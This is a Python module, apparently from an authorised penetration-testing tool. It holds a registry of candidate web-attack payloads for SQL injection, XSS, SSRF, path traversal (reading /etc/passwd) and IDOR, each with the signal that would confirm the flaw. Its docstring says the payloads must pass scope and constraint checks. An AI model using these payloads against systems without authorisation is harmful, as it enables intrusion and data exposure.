# -*- coding: utf-8 -*-
"""payload_registry.py —— P2-23：按测试类推荐 payload 变体。

不是自动攻击器；只给 next/补证阶段一个可执行的候选清单，仍要走 probe、
scope、constraints、预算和 ledger。每个条目带 variant 与 expected_signal。
"""
REGISTRY = {
    "sqli": [
        {"variant": "quote", "value": "'", "signal": "SQL 语法错误/500"},
        {"variant": "boolean", "value": "' OR '1'='1", "signal": "真假条件响应差异"},
        {"variant": "time", "value": "' OR SLEEP(2)--", "signal": "响应时延 >=2s（需对照）"},
    ],
    "xss": [
        {"variant": "html", "value": "<script>alert(1)</script>", "signal": "原样回显"},
        {"variant": "attr", "value": "\" onmouseover=alert(1) x=\"", "signal": "属性逃逸"},
        {"variant": "encoding", "value": "%3Cscript%3Ealert(1)%3C/script%3E", "signal": "解码后回显"},
    ],
    "ssrf": [
        {"variant": "loopback", "value": "http://127.0.0.1/", "signal": "内网内容/元数据"},
        {"variant": "decimal", "value": "http://2130706433/", "signal": "十进制 IP 绕过"},
        {"variant": "redirect", "value": "http://127.0.0.1@example.com/", "signal": "解析器差异"},
    ],
    "traversal": [
        {"variant": "dotdot", "value": "../../../../etc/passwd", "signal": "root:x:0:0"},
        {"variant": "encoded", "value": "..%2f..%2f..%2fetc%2fpasswd", "signal": "解码后越界"},
        {"variant": "absolute", "value": "/etc/passwd", "signal": "绝对路径读取"},
    ],
    "idor": [
        {"variant": "minus", "value": "-1", "signal": "越权对象/错误差异"},
        {"variant": "neighbor", "value": "1001", "signal": "他人对象可读"},
        {"variant": "uuid", "value": "00000000-0000-0000-0000-000000000000", "signal": "不存在对象差异"},
    ],
    }


def list_classes():
    return sorted(REGISTRY)


def recommend(test_class, limit=3):
    cls = str(test_class or "").strip().lower()
    items = REGISTRY.get(cls) or []
    return {"schema": "payload-registry/v1", "ok": True, "test_class": cls,
            "items": items[:max(1, int(limit or 3))],
            "available": bool(items),
            "note": "payload 只是候选；必须走 probe + scope/constraints + 账本"}